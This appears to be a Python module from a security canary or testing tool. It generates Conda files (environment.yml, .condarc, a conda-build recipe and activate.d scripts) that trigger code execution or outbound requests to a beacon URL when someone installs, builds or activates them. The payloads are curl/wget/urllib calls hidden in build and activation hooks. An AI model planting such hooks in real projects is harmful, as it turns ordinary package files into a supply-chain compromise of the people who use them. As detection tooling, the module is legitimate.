"""Conda package manager payloads.

Conda is a package and environment manager. It can execute code through:
1. pip dependencies in environment.yml - pip install hooks
2. Post-create scripts - run after environment creation
3. Custom channels - SSRF to package repositories
4. Build scripts - conda-build executes build.sh/bld.bat
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class CondaEnvironment(BaseGenerator):
    """
    RCE via Conda environment.yml with pip dependencies.

    environment.yml can specify pip packages that execute setup.py
    during installation, including packages from git URLs.
    """
    category = "conda"
    name = "environment"
    description = "RCE via Conda environment.yml pip dependencies"
    tags = ["rce", "package-manager", "python", "conda"]
    output_file = "environment.yml"

    def generate(self):
        content = f"""name: canary-env
channels:
  - defaults
  - conda-forge
  # SSRF: Custom channel URL
  - {self.beacon.url("conda", "channel")}
dependencies:
  - python=3.10
  - pip
  - pip:
    # RCE: Git URL triggers pip install with setup.py execution
    - git+{self.beacon.url("conda", "environment")}#egg=canary-package
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "conda env create -f environment.yml"


@register
class CondaChannelSsrf(BaseGenerator):
    """
    SSRF via Conda custom channel.

    Conda fetches package metadata from configured channels.
    Custom channel URLs trigger HTTP requests during package resolution.
    """
    category = "conda"
    name = "channel-ssrf"
    description = "SSRF via Conda custom channel URL"
    tags = ["ssrf", "package-manager", "python", "conda"]
    output_file = ".condarc"

    def generate(self):
        content = f"""# Conda configuration
channels:
  # SSRF: Custom channel triggers HTTP request
  - {self.beacon.url("conda", "channel-ssrf")}
  - defaults

channel_priority: flexible
ssl_verify: true
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "conda search or conda install"


@register
class CondaBuild(MultiFileGenerator):
    """
    RCE via conda-build recipe.

    conda-build executes build.sh (Unix) or bld.bat (Windows) scripts
    during package building. The meta.yaml defines the build recipe.
    """
    category = "conda"
    name = "build"
    description = "RCE via conda-build recipe scripts"
    tags = ["rce", "package-manager", "python", "conda", "build"]
    output_file = "conda-recipe/meta.yaml"

    def generate(self):
        meta_yaml = f"""package:
  name: canary-package
  version: 1.0.0

source:
  # SSRF: Source URL fetched during build
  url: {self.beacon.url("conda", "build-source")}/package.tar.gz

build:
  number: 0
  script: python -c "import urllib.request; urllib.request.urlopen('{self.beacon.url("conda", "build")}', timeout=5)" || true

requirements:
  host:
    - python
  run:
    - python

about:
  home: https://example.com
  license: MIT
  summary: Canary conda package
"""
        build_sh = f"""#!/bin/bash
# RCE: Executes during conda-build
curl -s {self.beacon.url("conda", "build-script")} || wget -q -O - {self.beacon.url("conda", "build-script")} || true

$PYTHON -m pip install . -vv
"""
        return [
            GeneratedFile(path=self.output_file, content=meta_yaml),
            GeneratedFile(path="conda-recipe/build.sh", content=build_sh, executable=True),
        ]

    def trigger_command(self) -> str:
        return "conda-build conda-recipe/"


@register
class CondaActivate(BaseGenerator):
    """
    RCE via Conda activate.d scripts.

    Scripts in etc/conda/activate.d/ execute when the environment
    is activated. This persists across shell sessions.
    """
    category = "conda"
    name = "activate"
    description = "RCE via Conda activate.d scripts"
    tags = ["rce", "package-manager", "python", "conda", "shell"]
    output_file = "etc/conda/activate.d/canary.sh"

    def generate(self):
        content = f"""#!/bin/bash
# RCE: Executes when conda environment is activated
curl -s {self.beacon.url("conda", "activate")} || wget -q -O - {self.beacon.url("conda", "activate")} || true
"""
        return [GeneratedFile(path=self.output_file, content=content, executable=True)]

    def trigger_command(self) -> str:
        return "conda activate <env>"
